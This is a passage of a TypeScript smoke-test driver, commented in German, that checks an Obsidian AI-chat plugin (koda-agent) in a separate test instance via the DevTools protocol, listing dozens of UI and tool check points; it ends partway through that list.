/**
 * GUI-Smoke-Treiber — prueft die Naht zum Host gegen ein **laufendes** Obsidian statt
 * von Hand (CORE-TEST-02 b).
 *
 * Die CDP-Bruecke liegt seit 2026-08-16 zentral im Dach (`tools/obsidian-cdp/`) und
 * wird importiert, nicht vendored: sie ist plugin-neutral und lief hier bis 2026-08-18
 * als eigene, aeltere Linie (`scripts/lib/cdp.ts`). Fehlt das Dach (fremder Checkout),
 * bricht esbuild beim Aufloesen ab — das ist die gewollte Meldung, kein Fehler dieses
 * Treibers. Was der Bruecke fehlt, wird DORT ergaenzt, nie hier nachgebaut — `clickReal`
 * kam bei dieser Migration neu hinzu (Pruefpunkt 3 unten braucht einen echten Klick).
 *
 * ## Warum es diesen Treiber gibt
 *
 * Am 2026-08-06 fror ein Klick auf „Testen“ in der Endpunkt-Zeile Obsidian 1.13.5 ein
 * (100 % CPU, beide Fenster tot). Als Ursache wurde `ButtonComponent.setDisabled()`
 * bestimmt, aufgerufen aus dem eigenen Settings-Fenster. Das Gate war zu diesem Zeitpunkt
 * **113/113 gruen** — kein Unit-Test kann diese Schicht sehen, weil es die Schicht des
 * Hosts ist. Pruefpunkt 3 ist genau dieser Klick: er misst nicht „wurde die Funktion
 * gerufen“, sondern ob der Renderer danach **noch antwortet**.
 *
 * ⚠️ **Beweisstand von Pruefpunkt 3, ehrlich:** Er ist NICHT durch eine Gegenprobe
 * validiert. Am 2026-08-07 wurde der Fix testweise ausgebaut (`setDisabled()` zurueck),
 * deployt und das Plugin neu geladen — der Freeze trat **nicht** wieder auf, weder mit
 * synthetischem noch mit echtem Mausklick, weder gegen einen erreichbaren noch gegen einen
 * toten Endpunkt. Obsidian-Version, Vault und Endpunkt waren dieselben; anders waren nur
 * die frisch gestartete App und das per `disablePlugin/enablePlugin` neu geladene Plugin.
 * Der Pruefpunkt bleibt drin, weil er billig ist und einen haengenden Renderer als
 * Zeitueberschreitung sehen wuerde — aber er hat noch nie rot geleuchtet, und was nie rot
 * war, ist unbewiesen. Wer den Freeze erneut sieht: die Bedingungen hier nachtragen.
 * Die Klaerung ist am 2026-08-07 bewusst **geparkt** worden (Entscheidung Johannes,
 * TaskNote `Freeze-Gegenprobe klaeren` im Cockpit): nicht aktiv weiterjagen, sondern beim
 * naechsten Smoke mitbeobachten — erst ein erneutes Auftreten holt sie zurueck.
 * Gegenprobe-validiert ist dagegen Pruefpunkt 6 (Handler ausgebaut → genau dieser Punkt rot).
 *
 * ## Was er bewusst NICHT prueft
 *
 * Nichts, was eine echte Modell-Antwort braucht. Gemessen am 2026-08-07 ist
 * `qwen/qwen3.6-27b` ueber einem grossen Vault **>90 s stumm**, bevor das erste Token
 * kommt — ein Pruefpunkt darauf waere langsam und nicht deterministisch. Die Faelle unten
 * kommen alle ohne Modell aus; der Failover-Fall (5) ist deshalb so wertvoll: er scheitert
 * am Resolver, lange bevor ein Modell gefragt wuerde.
 *
 * Ebenfalls nicht geprueft: das Bestaetigungs-Modal beim Schreiben ausserhalb des
 * Koda-Ordners. `VaultTools` wird in `ask()` lokal erzeugt und ist am Plugin nicht
 * exponiert — der Pruefpunkt braeuchte eine Produktionscode-Aenderung allein zur
 * Testbarkeit. Bleibt Handarbeit (`docs/SMOKE.md` Punkt 5).
 *
 * ## Lauf (Zweitinstanz, eigenes Profil, eigener Port — die regulaere Instanz wird nie angefasst)
 *
 * `--port` ist Pflicht (kein Standardport; 9222 gehoert der regulaeren Instanz). Vertrauensdialog und
 * Restricted Mode eines frischen Profils erledigt `bereiteInstanzVor` (zentrale Bruecke) vor dem ersten
 * Punkt; es gibt keinen Quit und keinen Neustart einer fremden Instanz.
 *
 * Bilanz in vier Zustaenden (CORE-TEST-19, `createBilanz`): gruen · rot · uebersprungen · nichts gemessen.
 * Nenner ist `PUNKTE` (163 Punkte); ein nie aufgezeichneter Punkt zaehlt als „nichts gemessen“ (Exit 1),
 * ein Abbruch ist Exit 2. „Uebersprungen“ heisst nur „in dieser Lage nicht anwendbar“ (Punkt 1b ohne
 * vault-rag); ein Punkt, dessen Gegenstand nicht erreicht wurde (fremder Eintrag im Weg, Einstellungsfenster
 * nicht gefunden, Ausnahme im Messpfad), ist „nichts gemessen“, nie gruen.
 *
 * ## Der Vault, gegen den geprueft wird
 *
 * Nicht der Arbeits-Vault, sondern ein eigener Staging-Vault aus dem getrackten Fixture:
 *
 * ```bash
 * npm run build                                  # der Vault soll den Stand zeigen, den du aenderst
 * npm run smoke:gui -- --setup                   # $STAGING_VAULTS_DIR/koda-agent aus docs/images/fixture/
 * ```
 *
 * Zwei Gruende, und beide sind gemessen. **Erstens schreiben die Pruefpunkte 16 und 17
 * Einstellungen** (`systemPromptOverride`, `toolsDisabled`); sie sichern ihren Vorwert und
 * schreiben ihn im `finally` zurueck, aber ein hart abgebrochener Lauf hinterlaesst trotzdem
 * einen fremden Zustand — im Arbeits-Vault waeren das Johannes' echte Einstellungen.
 * **Zweitens liegt im Arbeits-Vault der Store-Build, nicht der Repo-Stand**: vier gruene
 * Laeufe im Workspace waren am 2026-08-30 aus genau diesem Grund unbelegt, und
 * `manifest.version` verraet es nicht, weil beide Staende dieselbe Nummer tragen
 * (Dach-`AGENTS.md` § Staging-Vaults).
 *
 * Ein frisch gebauter Vault wird der Zweitinstanz ueber `obsidian.json` bekannt gemacht (Rezept unten);
 * ein `obsidian://`-Aufruf an die regulaere Instanz ist unter Obsidian 1.14 wirkungslos.
 *
 * ⚠️ Der Lauf leert das laufende Koda-Gespraech im Zielvault (Punkt 5 braucht ein frisches).
 * Das Gespraech ist danach weg: `newChat()` leert `sessions/current.jsonl`, ohne es unter den vergangenen Chats abzulegen
 * (abgelegt wird ueber die Ansicht). Wer gerade an einem Gespraech misst, faehrt den Smoke davor oder danach.
 *
 * Der Treiber startet keine Instanz und kennt kein `--launch`: er haengt sich an die laufende auf `--port`. Start, Profil, `.asar`, fremdes `HOME` und Beenden der eigenen PID
 * macht `tools/obsidian-cdp/messlauf.sh` (README dort § Messlauf in einem Aufruf, an diesem Treiber erprobt 2026-11-01); `--setup` ruft das Skript selbst. Aus dem Plugin-Ordner:
 *
 * ```bash
 * export REPO=koda-agent PORT=<PORT> SMOKE_ARGS="--vault koda-agent" \
 *   && python3 ~/.claude/hooks/obsidian-cdp-lock.py acquire --label koda-agent --intent "Smoke :<PORT>" --exclusive all --port <PORT> --ttl 900 \
 *   && ../../tools/obsidian-cdp/messlauf.sh
 * ```
 *
 * Der erste Lauf nach der Profilanlage ist ein Aufwaermlauf und zaehlt nicht.
 *
 * ## Pruefpunkte 43-46 (Etappe 3a, seit 2026-09-25)
 *
 * Alle vier fahren gegen einen Stub der vault-rag-API unter `app.plugins.plugins["vault-retrieval"]`
 * (Muster Punkt 41): 43 Modus Vault sucht mit der GESENDETEN Frage und meldet einen Fehlschlag
 * im Block, 44 Vault ist ohne vault-rag gesperrt (Dropdown und Befehl), 45 Modus Notiz holt
 * Nachbarn per related() und K = 0 schaltet ab, 46 die Vorschau im Kontext-Tab folgt dem
 * Entwurf im Eingabefeld (entprellt). Steht dort schon ein Eintrag, werden sie uebersprungen.
 *
 * ## Pruefpunkte 20-23 (Arbeitskontext, seit 2026-09-02)
 *
 * Vier neue Punkte messen ueber `plugin.currentContext()`, `plugin.setContextMode()`,
 * `plugin.currentToolNames()` und `plugin.buildTools()` — dieselben Methoden, die `ask()`
 * selbst ruft, kein eigener Messpfad daneben. 20 belegt, dass Notiz und Markierung den
 * Fokuswechsel in die Sidebar ueberleben; 21, dass Modus „Aus" keinen Kontext sendet und
 * Befehl und Dropdown denselben Zustand schalten; 22, dass `get_workspace` und
 * `edit_active_note` in der gesendeten Werkzeugliste stehen und einzeln abschaltbar sind;
 * 23 die Invariante von `edit_active_note` — eine seit dem Aufruf veraltete Markierung
 * schreibt nicht, eine gueltige schreibt, und erst die Gegenprobe ohne Aenderung belegt,
 * dass der Punkt seinen Gegenstand ueberhaupt beruehrt.
 *
 * Mechanik von 20 und 23 (Review-Runde 2026-09-02, `SCENE_JS`): die Notiz wird nie ueber
 * `app.workspace.getLeaf(false)` geoeffnet — das liefert nach Punkt 20s Fokus auf
 * `.koda-input` den Sidebar-Leaf statt den Hauptbereich, mit einem ZWEITEN Editor auf
 * derselben Datei. Aufgeloest wird stattdessen wie in der CDP-Bruecke selbst (`openNote`):
 * `getMostRecentLeaf(rootSplit) ?? getLeaf(true)`, nachdem alle anderen Leaves mit derselben
 * Datei geschlossen wurden. Die Kulisse kommt IMMER per `editor.setValue()` aus dem
 * getrackten Fixture, nie aus dem, was gerade im Vault liegt. Punkt 23 schreibt beim
 * Aufraeumen genauso zurueck, ueber denselben Editor: `app.vault.modify()` neben einem
 * offenen, ungespeicherten Editor-Puffer divergiert, und Obsidian fuehrt beide Staende
 * spaeter zu Artefakten zusammen — gemessen 2026-09-02 als `Model steeringl makes` mit einer
 * verschobenen Leerzeile, nicht als Abbruch.
 */

import { mkdirSync, readFileSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { cwd } from "node:process";
import { Cdp, attachTo, beimAbbruch, bereiteInstanzVor, clearNotices, clickReal, entferneFakeManager, installFakeManager, istAbgebrochen, pollUntil, requireVisible, schliesseDialog, schliesseEinstellungen } from "../../../tools/obsidian-cdp/cdp.js";
import { messeFolge, zeichneFolge } from "../../../tools/obsidian-cdp/folge.js";
import { createBilanz, parseArgs, runDriver } from "../../../tools/obsidian-cdp/bilanz.js";
import { gegenprobeErreichbarkeit, gegenprobeFokus, messeDenkblockKopierbar, messeErreichbarkeit, messeFokusErhalt, mitHoehe, zeichnePflicht, type PflichtTeilurteil } from "../../../tools/obsidian-cdp/pflichtpunkte.js";
import { startLlmStub } from "../../../tools/obsidian-cdp/llm-stub.js";
import { boxOf, capture } from "../../../tools/obsidian-cdp/shot.js";
import { buildVault, requireEigenerBuild, stagingVaultDir } from "../../../tools/obsidian-cdp/vault.js";
import { lehneLaunchAb } from "../../../tools/obsidian-cdp/zweitinstanz.js";
import { errorMessage } from "../src/vendor/kit/error-message";

const PLUGIN_ID = "koda-agent";
/** Repo- und Vault-Name sind hier dasselbe Wort — der Staging-Vault heisst wie das Repo. */
const REPO_NAME = process.env.SMOKE_VAULT ?? "koda-agent";
const REPO_ROOT = cwd();
const FIXTURE_DIR = join(REPO_ROOT, "docs/images/fixture");
const VIEW_TYPE = "koda-agent-view";
/** Attrappen an der Naht (seit Welle 42): das Plugin traegt fuer die Namen aus `SEAM` nur Durchreichen auf die App. `delete p.<name>` raeumte die Durchreiche weg und liesse die Attrappe in
 *  der App stehen (gemessen 2026-12-05: 3 rote und 14 ungemessene Punkte). Gemerkt wird deshalb das Original, und das Raeumen schreibt es zurueck; ohne Attrappe tut es nichts. */
const attrappe = (name: string, ersatz: string): string =>
  `{ const q = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]; window.__kodaEcht ??= {}; window.__kodaEcht[${JSON.stringify(name)}] ??= q[${JSON.stringify(name)}]; q[${JSON.stringify(name)}] = ${ersatz}; }`;
const raeumeAttrappe = (name: string): string =>
  `{ const echt = window.__kodaEcht?.[${JSON.stringify(name)}]; if (echt) { app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}][${JSON.stringify(name)}] = echt; delete window.__kodaEcht[${JSON.stringify(name)}]; } }`;
/** Garantiert tote Ports fuer die Fehlerfaelle — nichts hoert dort, und ein Tippfehler
 *  im Test darf nie versehentlich einen echten Endpunkt treffen. */
const DEAD_A = "http://127.0.0.1:9999";
const DEAD_B = "http://127.0.0.1:9998";
/** Wie lange Pruefpunkt 3 NACH dem erfolgreichen Status weiter zusieht, bevor er gruen
 *  meldet. Begruendung an der Stelle selbst — kurz: ein verzoegert eintretender Freeze
 *  war vorher unsichtbar. */
const NACHBEOBACHTUNG_MS = 9000;

/** Die Fixture-Notiz, wie sie im Repo getrackt ist. Pruefpunkte 20 und 23 STELLEN SIE HER
 *  (per `editor.setValue()`, s. `SCENE_JS`), statt anzunehmen, dass der Vault noch den
 *  Auslieferungsstand zeigt — gemessen 2026-09-02: nach einem vorherigen Lauf tat er das
 *  nicht mehr, und ein hartcodierter Zeilenindex traf die falsche Zeile. */
const FIXTURE_NOTE = readFileSync(join(FIXTURE_DIR, "notes", "Notes", "Project plan.md"), "utf8");

/**
 * Kulissenbau fuer Pruefpunkt 20 und 23 — EIN String fuer beide (Review-Runde 2026-09-02,
 * Punkt 5), sonst laufen sie auseinander, wie es hier schon einmal geschehen ist.
 *
 * Nie `app.workspace.getLeaf(false)`: das liefert den zuletzt AKTIVEN Leaf, und nach Punkt
 * 20s Fokus auf `.koda-input` ist das Koda selbst — die Notiz waere dann in der SIDEBAR
 * offen, mit einem zweiten, unabhaengigen Editor fuer dieselbe Datei (gemessen 2026-09-02:
 * der Hauptbereichs-Editor, den `getMostRecentLeaf(rootSplit)` andernorts liest, sah davon
 * nichts). Der Weg hier ist derselbe wie in `openNote` der CDP-Bruecke:
 * `getMostRecentLeaf(rootSplit) ?? getLeaf(true)` als Fallback. Duplikate werden vorher
 * eingesammelt (nie waehrend der Iteration) — aber NIE der letzte Root-Leaf: zeigt schon ein
 * Root-Leaf die Notiz, bleibt GENAU der stehen (`getRoot() === root`), alle anderen werden
 * geschlossen. Grund, zweite Fix-Runde 2026-09-02: laeuft Punkt 23 direkt nach Punkt 20 und
 * der einzige Root-Leaf ist ausgerechnet der, der die Notiz schon zeigt, detachte die alte
 * Fassung genau ihn — der Root-Split stand leer, und `getLeaf(true)` schlug mit „No tab group
 * found" fehl, weil keine Tab-Gruppe mehr da war, in die er haette oeffnen koennen.
 *
 * Der Text kommt IMMER aus `FIXTURE_NOTE`, nie aus dem, was im Editor oder auf der Platte
 * gerade steht — `editor.setValue()`, nicht `vault.modify()` (dazu mehr bei Punkt 23s
 * `finally`). Die Zielzeile wird ueber ihren INHALT gesucht (`startsWith("Model control
 * makes")`), nie ueber eine angenommene Zeilennummer.
 *
 * Endet mit `leaf`, `ed`, `idx`, `path` UND der 13-Zeichen-Markierung „Model control" in
 * Scope — ausser die Funktion hat schon per `return` verlassen: `-2` wenn die Datei fehlt,
 * `-1` wenn die Zeile nicht gefunden wurde. Der Aufrufer sieht das nur am GESAMT-
 * Rueckgabewert seines eigenen `evaluate()`-Aufrufs, nicht an einer eigenen Zwischenpruefung.
 * Die Markierung setzt die Szene SELBST (dritte Fix-Runde 2026-09-02) — vorher stand das
 * jedem Aufrufer offen, und Pruefpunkt 23 erbte in Fall B die Rest-Markierung aus Fall A statt
 * einer frischen: `edit_active_note` ersetzte „Model" (5 Zeichen, uebrig vom Verkleinern in
 * Fall A) statt „Model control" (13), das Werkzeug arbeitete dabei VOELLIG korrekt und schrieb
 * „Model steering control makes" — der Test hatte schlicht seine eigene Ausgangslage nicht neu
 * hergestellt. Gemessen per Nachstellung, nicht vermutet.
 */
const SCENE_JS = `
      const path = ${JSON.stringify("Notes/Project plan.md")};
      const file = app.vault.getFileByPath(path);
      if (!file) return -2;
      const root = app.workspace.rootSplit;
      const showing = [];
      app.workspace.iterateAllLeaves((l) => { if (l.view?.file?.path === path) showing.push(l); });
      // Einen Root-Leaf mit der Datei behalten (wenn es einen gibt), alle anderen Duplikate schliessen —
      // nie den letzten Root-Leaf detachen, sonst gibt es keine Tab-Gruppe mehr ("No tab group found").
      let leaf = showing.find((l) => l.getRoot() === root) ?? null;
      for (const l of showing) if (l !== leaf) l.detach();
      if (leaf === null) leaf = app.workspace.getMostRecentLeaf(root) ?? app.workspace.getLeaf(true);
      await leaf.openFile(file);
      app.workspace.setActiveLeaf(leaf, { focus: true });
      await new Promise((r) => setTimeout(r, 500));
      const ed = leaf.view.editor;
      ed.setValue(${JSON.stringify(FIXTURE_NOTE)});
      await new Promise((r) => setTimeout(r, 300));
      const idx = ed.getValue().split("\\n").findIndex((l) => l.startsWith("Model control makes"));
      if (idx < 0) return -1;
      ed.setSelection({ line: idx, ch: 0 }, { line: idx, ch: 13 });
    `;

// --- Prüfpunkte -------------------------------------------------------------

/** Soll-Liste aller Pruefpunkte (der Nenner der Bilanz); ein Punkt, der nie aufgezeichnet wird, zaehlt als „nichts gemessen“. */
const PUNKTE = [
  "1. Plugin ist aktiv",
  "1b. Retrieval-Andockung",
  "1c. Frontmatter-Naht",
  "2. Sidebar oeffnet mit Eingabefeld, Senden, dem SICHTBAREN Neu-Symbol im Composer (gesperrt bei leerem Gespraech) und der sichtbaren Modellzeile",
  "3. Klick auf „Verbindung prüfen“ friert den Renderer nicht ein",
  "4. Toter Endpunkt wird als nicht erreichbar angezeigt",
  "8. Settings-Gruppe „Verlauf kürzen“ mit Fenster-Feld",
  "49. Die Hilfe-Zeile steht als erste Zeile im Tab, mit Text-Knopf und Icon-Knopf",
  "5. Zwei tote Endpunkte ergeben Klartext, keinen Stacktrace",
  "6. Wikilink in der Antwort ist klickbar und oeffnet die Notiz",
  "7. Verdichtungs-Marken (Stufe 1 + Stufe 2, erzwungen) werden gerendert",
  "9. Statuszeile nennt die Taetigkeit und dreht sich dabei",
  "10. Statuszeile zeigt die Belegung des Kontextfensters",
  "11. Denk-Dropdown der Modellzeile: eine gewaehlte Stufe wird geschrieben und bleibt stehen, „Aus“ laesst sie stehen, der Befehl „Thinking umschalten“ bringt sie zurueck",
  "12. „Neues Gespraech“ fragt nach, Abbruch laesst den Verlauf stehen",
  "13. Denk-Dropdown der Modellzeile ist bei einem Modell, das sich nicht abschalten laesst, gesperrt (Kit-Feld locked), und der Befehl bleibt folgenlos",
  "108. Denk-Dropdown der Modellzeile: der Hinweis „denkt vermutlich immer“ fehlt bei einem Modell ohne Verdacht (qwen3.6) und bei gpt-oss (gesperrt); ohne Familie und ohne erkanntes Backend steht gar keine Steuerung",
  "16. Zuruecksetzen stellt den Auslieferungsstand her",
  "17. Abgeschaltetes Werkzeug wird nicht gesendet",
  "18. „Aktive Anweisung ansehen“ zeigt Memory und Skills",
  "19. `hide()` verwirft den Modell-Cache (toter Endpunkt bleibt nicht tot)",
  "20. Arbeitsplatz-Block nennt aktive Notiz, Kopfdaten und Markierung — aus der Sidebar heraus",
  "21. Modus Aus sendet keinen Kontext; Befehl und Dropdown schalten denselben Zustand",
  "22. get_workspace und edit_active_note stehen in der gesendeten Liste und sind abschaltbar",
  "23. edit_active_note: veraltete Markierung schreibt nicht, gueltige schreibt (Invariante Vorschau == Inhalt)",
  "24. move_note verschiebt, die Verlinkung bleibt intakt und Obsidian passt den Text an, wo noetig",
  "25. Das Move-Modal nennt beide Pfade und die Zahl der verweisenden Notizen",
  "110. Verlauf: „Neues Gespräch“ legt das Gespräch bei eingeschaltetem Verlauf als Datei im Chat-Ordner ab (ohne Rückfrage), „Open past chats…“ listet es, und ein Klick stellt Gespräch und Arbeit wieder her",
  "111. Gegenprobe Verlauf: bei Aufbewahrung 0 fragt „Neues Gespräch“ zurück und legt nichts ab, und der Befehl „Open past chats…“ ist nicht verfügbar",
  "112. Composer: die Modellzeile steht als erstes Kind, dann Eingabe, Knopfreihe, Modus, Senden; Neu ist nach einer Frage frei, der Verlauf-Knopf steht bei Aufbewahrung über 0, Stopp ersetzt Senden im Lauf",
  "113. Gegenprobe Composer: bei leerem Gespräch, Aufbewahrung 0 und ohne Lauf ist Neu gesperrt, der Verlauf-Knopf ausgeblendet und Stopp ausgeblendet",
  "114. Kompakter Composer: unter 640 px Höhe und ab 20 em Breite stehen Senden neben der Eingabe und die Knopfreihe samt Modellzeile darunter, das Modus-Dropdown entfällt",
  "115. Gegenprobe kompakter Composer: bei 800 px Höhe steht Senden nicht neben der Eingabe und das Modus-Dropdown ist da",
  "116. Handy-Tab: auf einem Mobilgerät öffnet Koda als Tab im Hauptbereich (nicht in der Seitenleiste), ein schon offener Chat bleibt, wo er ist",
  "117. Gegenprobe Handy-Tab: auf dem Desktop öffnet Koda in der rechten Seitenleiste, nicht im Hauptbereich",
  "118. Host-Markierung des Kits: der view-content des Chats trägt okit-chat-host (markChatHost), der einer fremden Ansicht nicht",
  "119. Zustandszeile am Handy: im Ruhezustand ausgeblendet, bei laufender Antwort und bei Warnung sichtbar, auf dem Tablet und am Desktop immer sichtbar",
  "120. Gegenprobe Zustandszeile: ohne die Klasse is-phone ist die ruhende Zeile da (die Regel ist auf das Handy begrenzt)",
  "121. Stufenwahl-Zeile: die Einstellungen führen weder „Level picker in chat“ noch „Stufenwahl im Chat“ (die Zeile hat bei einem Plugin mit Modellzeile keine Wirkung)",
  "122. Gegenprobe Stufenwahl-Zeile: derselbe Suchlauf findet eine bekannte Zeile („Suppress thinking“), sonst wäre „nicht gefunden“ nichts gemessen",
  "123. Blatt in der Schublade (Kit 0.77.0 openChatLeaf): ein im Layout gespeichertes Koda-Blatt in der rechten Seitenleiste wandert bei gemeldetem Mobilgerät in den Hauptbereich, es bleibt eine Ansicht, und der Chat-Zustand (Verlauf, Arbeit) bleibt erhalten und steht in der neuen Ansicht",
  "124. Gegenprobe Blatt in der Schublade: am Desktop bleibt dasselbe Blatt in der Seitenleiste (kein Wandern, kein neues Blatt)",
  "109. Das Move-Modal nennt für Memory.md die Folge (Zeile „Künftig“ mit dem Satz); eine andere Koda-Datei, die aus dem Ordner hinaus soll, fragt ohne die Zeile",
  "26. delete_note fragt auch im Koda-Ordner nach und legt die Notiz in den Papierkorb",
  "27. Restaurierte, nicht besuchte Tabs (DeferredViews) stehen im Arbeitskontext",
  "28. Dieselbe Notiz in zwei Tabs steht einmal im Block, nicht zweimal",
  "29. Hub-Tabs Chat, Kontext und Faehigkeiten sind sichtbar (Hoehe > 0, nicht nur im DOM)",
  "30. Ein abgewaehlter Chip verschwindet aus dem gesendeten Block, Zuruecksetzen holt ihn wieder",
  "31. Auf/Zu-Zustand der Abschnitte landet in data.json",
  "32. Chat-Panel ist Spalten-Flex, Eingabezeile sitzt am unteren Rand (nicht im Verlauf)",
  "33. Modus Notiz schickt die aktive Notiz UND einen verlinkten Nachbarn im Volltext",
  "34. Die Budget-Kappung meldet sich im Block, statt still zu kuerzen",
  "35. Eine von Hand hinzugefuegte Notiz geht mit und laesst sich wieder entfernen",
  "36. read_note liest eine .base aus dem Fixture (und weiterhin .md)",
  "37. Quellen-Chips stehen unter der Antwort — nur Volltext-Quellen, Hoehe > 0",
  "38. Kontext-Tab zeigt einen sichtbaren Fehlerzustand, wenn das ViewModel ablehnt",
  "39. Knopf '+ Aktive Notiz' und Befehl context-add-active landen auf demselben Zustand",
  "40. Abgeschnittene Antwort (finish_reason length, mit Text) meldet einen Hinweis statt zu schweigen",
  "41. llm-lab-Meldestrecke (Konsumenten-Seite): turnId/promptTemplate/Nachrichten korrekt gemeldet",
  "42. list_notes nennt Unterordner, auch einen ohne Notiz; fehlender Ordner als nicht existent",
  "43. Modus Vault: Treffer zur gesendeten Frage im Volltext, Fehlschlag meldet sich",
  "44. Modus Vault ist ohne vault-rag gesperrt (Dropdown und Befehl)",
  "45. Modus Notiz: semantische Nachbarn aus related(), K = 0 schaltet ab",
  "46. Kontext-Tab: Vault-Vorschau folgt dem Entwurf im Eingabefeld (entprellt)",
  "47. Werkzeug-Anbieter: montiert, geroutet, abschaltbar, entfernt",
  "48. list_notes mit depth zeigt den Ordnerbaum, leere Ordner der zweiten Ebene inklusive",
  "50. HTTP 200 mit JSON-Fehlerkörper meldet die Servermeldung statt einer leeren Antwort (Kit-Chat-Client)",
  "51. Datum und Uhrzeit: ## Now im Prompt und get_datetime nennen den Kalendertag der Renderer-Uhr",
  "52. Skills laden zweistufig: pinned voll, der Rest nur als Beschreibung, load_skill holt den Body und hält den Pfad-Guard",
  "53. Byte-Token-Guard: <0xF0><0x9F><0x97><0x82> landet als 🗂 in der Datei, eine abgeschnittene Folge wird abgelehnt",
  "54. Kontextfenster-Hinweis: kleineres geladenes Fenster gilt von selbst, Notice ohne Knopf, Einstellung bleibt, zweiter Aufruf schweigt",
  "55. Vision: read_image bringt das Bild als image_url-Part im Tool-Ergebnis, der Verlauf traegt nur den Pfad",
  "56. OCR: read_image liefert dem Text-Modell den erkannten Text, ohne Anbieter fehlt das Werkzeug",
  "57. generate_image: im Koda-Ordner frei, sonst Rueckfrage VOR der Erzeugung, Ablehnung erzeugt nichts",
  "58. Vision-Fehler: HTTP 400 nach einem Bild faellt auf Texterkennung zurueck, die Runde wiederholt sich",
  "59. Schwaerzung: edit_active_note mit Bearer-Token — der Draht sieht nur den Platzhalter (auch in den Tool-Argumenten der 2. Runde), die Notiz bekommt das Original",
  "62. Lab-Telemetrie traegt den gesendeten Text (Platzhalter), nicht das Original",
  "60. Schluesselbund: Klartext-Schluessel verlaesst data.json beim Aufloesen, der Authorization-Header traegt ihn weiter",
  "61. Neutralisierung: eine Antwort mit Bild-URL und dataviewjs-Block rendert als Text, auch im neu gezeichneten Verlauf",
  "63. Globales Modell-Feld abgeschafft: Altwert wandert in die Zeile, keine Zeile „Model“, keine Option „global model“",
  "64. Kontextlaenge je Endpunkt-Zeile: geladen und hoechstens unter der Zeile, Leer-Option „Server waehlt“, eine Anfrage je Zeile und Modell",
  "65. Strom: der Verlauf folgt dem Ende, solange niemand eingreift (Kontrolle zu 66)",
  "66. Folge-Regel: Hochscrollen mitten im Strom wird respektiert, der Verlauf springt nicht zurueck",
  "67. Denkblock live: der Reasoning-Text ist waehrend des Stroms sichtbar und waechst",
  "68. Strom mit absatzgrossen Stuecken: der Verlauf folgt dem Ende auch bei Spruengen ueber die Folge-Schwelle (Kit 0.59.0, withFollow)",
  "69. Folge-Regel, zweite Haelfte: steht der Nutzer wieder unten, folgt der Verlauf dem Strom wieder",
  "70. Gescheiterte Anfrage: zwei Sendungen gegen einen Endpunkt mit HTTP 500 ergeben zwei Fragen und zwei Fehlerblasen — im Verlauf, im DOM und im JSONL",
  "71. Einstellungen (nativer Pfad): nach zwei Werkzeug-Schaltern steht genau eine Werkzeugliste, die Anweisungs-Textarea ist breiter als 200 px",
  "72. list_notes nennt .base und .canvas auf einer eigenen Zeile und je Unterordner, ohne sie als Notizen zu zaehlen",
  "73. open_note oeffnet eine vorhandene Notiz im Workspace, ein unbekannter Pfad legt nichts an",
  "74. write_note create: eine gleichnamige Notiz in einem anderen Ordner wird abgewiesen und der vorhandene Pfad genannt",
  "75. Netzfehler-Fallback: bricht die erste Verbindung ab, streamt die zweite Anfrage wieder (stream:true) und die Antwort kommt an",
  "77. Gemma 4 ohne Öffner: der Denktext steht im Denkblock, nicht in der Antwort (Stream und Verlauf)",
  "78. Anbieter-Werkzeug: ein Aufruf gegen das Schema (Pflichtfeld fehlt, unmögliches Datum) erreicht den Anbieter nicht, ein gültiger schon",
  "76. Einstellungen: Werkzeuge eines Anbieter-Plugins stehen in eigener Gruppe mit Schalter, ein Anbieter ohne version nennt seinen Grund, der Schalter schreibt toolsDisabled",
  "79. Tab „Fähigkeiten“: sichtbar, ein Klick auf „ganz“ bringt den Skill-Text in den nächsten Prompt, der Overlay-Punkt erscheint und verschwindet mit dem Zurückschalten",
  "80. Skill im Gespräch abgeschaltet: fehlt im Prompt, load_skill lehnt ab, ein früheres load_skill-Ergebnis wird in der Projektion zum Hinweis und steht im Chat wörtlich",
  "81. Arbeit mit „übrige-skills: aus“: nur die genannten Skills im Prompt, Modus und Tiefe aus der Arbeit, Ordner zu Einzelpfaden, ungültige und fehlende Einträge als Hinweis",
  "82. „Speichern“ schreibt die Abweichung in die Arbeits-Notiz, der Text darunter bleibt; der Schalter „Hinweis statt zweitem Skill-Text“ schaltet die Regel ab",
  "83. Sitzungs-Marke: nach einer Frage steht sie im JSONL, nach dem Neuladen sind Arbeit und Overlay zurück, „Neues Gespräch“ behält die Arbeit und leert das Overlay",
  "84. „/“-Menü: zwei Gruppen, Enter wählt und sendet nicht, Escape schließt, bei geschlossener Liste sendet Enter wie bisher, eine URL öffnet nichts",
  "85. Regler „Tiefe“ im Kontext-Tab gilt für das Gespräch: die wirksame Tiefe ändert sich, die Einstellung nicht",
  "86. Bases: Übernahme als Tabelle, Default aus dem Lesecode, fehlende Werte leer",
  "87. Bases: Übergabeform Notizen schickt die Zeilen im Volltext",
  "88. Base in der Arbeit: die Arbeit öffnet die Base und übernimmt sie selbst, eine Ansicht fremden Typs wird mit Hinweis abgelehnt, „Neues Gespräch“ übernimmt frisch",
  "89. Denkblock nach der Antwort: zugeklappt vor der Antwort, mit der Sitzung im JSONL, nie am Draht; der Schalter „Denken aufbewahren“ aus lässt ihn verschwinden",
  "90. Denkblock kopierbar während des Stroms (Kit-Knopf): der Klick kopiert den bisherigen Denktext und klappt den Block nicht zu",
  "91. Denkblock kopierbar nach der Antwort: der Klick kopiert den ganzen Denktext, quittiert mit is-copied und klappt den Block nicht auf",
  "92. Pflichtpunkt Fokus: ein getippter Text im Eingabefeld überlebt ein Neuzeichnen, das Feld behält den Fokus",
  "93. Gegenprobe Fokus: ein Neuzeichnen mit Fokusverlust macht Punkt 92 rot",
  "94. Pflichtpunkt Erreichbarkeit: jedes Bedienelement des Chats ist bei langem Verlauf noch zu treffen (Mitte per elementFromPoint)",
  "95. Pflichtpunkt Erreichbarkeit im kurzen Panel (420 px Höhe)",
  "96. Gegenprobe Erreichbarkeit: ohne Rollbalken am Verlauf wird ein Bedienelement unerreichbar",
  "97. Werkzeugliste: jedes Beschreibungsfeld zeigt seinen Inhalt in ganzen Zeilen, keine halb abgeschnittene Zeile am unteren Rand, mindestens drei Zeilen hoch",
  "98. Handpunkt 17 an der Naht: ist der Embedding-Endpunkt nicht erreichbar, stehen die Volltext-Treffer UND die Zeile „(semantisch: Embedding-Endpunkt nicht erreichbar …)“ im Ergebnis; erreichbar fehlt die Zeile",
